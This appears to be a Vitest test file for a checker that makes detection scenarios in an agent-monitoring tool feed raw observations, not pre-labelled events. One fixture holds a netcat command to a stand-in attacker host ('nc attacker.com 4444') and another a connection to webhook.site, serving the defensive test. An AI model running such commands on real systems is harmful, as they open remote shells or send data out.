// The checks a scenario file makes on its own detection steps: no event the
// file labelled itself, and no classification on the observations it feeds.

import { describe, expect, it } from 'vitest';
import { labelledEventCalls, labelsOn } from './unlabelled-steps';

describe('unlabelled detection steps', () => {
  it('finds a step that injects an event with its own category and severity', () => {
    const source = [
      "await arp.injectEvent({ source: 'process', category: 'violation', severity: 'high', description: 'sh' });",
      "await arp.getEventEngine().emit({ source: 'network', category: 'threat', severity: 'critical', description: 'c' });",
      'await arp.injectEvent!(event);',
    ].join('\n');

    expect(labelledEventCalls(source)).toEqual(['.injectEvent(', '.emit(', '.injectEvent!(']);
  });

  it('finds none in a step that feeds raw observations', () => {
    const source = [
      '// the step once called arp.injectEvent({ ... }) here',
      "await arp.observeConnections!([{ remoteAddr: 'webhook.site', remotePort: 443 }]);",
      "await arp.observeProcesses!([{ pid: 4_000_001, command: 'nc attacker.com 4444', user: 'agent', cpu: 0 }]);",
      "await arp.observeFileChange!({ eventType: 'change', path: file });",
      "const violations = arp.getEventsByCategory('violation');",
    ].join('\n');

    expect(labelledEventCalls(source)).toEqual([]);
  });

  it('names the classification fields an observation carries', () => {
    const raw = { remoteAddr: 'webhook.site', remotePort: 443 };

    expect(labelsOn([raw])).toEqual([]);
    expect(labelsOn([raw, { ...raw, category: 'threat', severity: 'critical' }])).toEqual(['1.category', '1.severity']);
  });
});
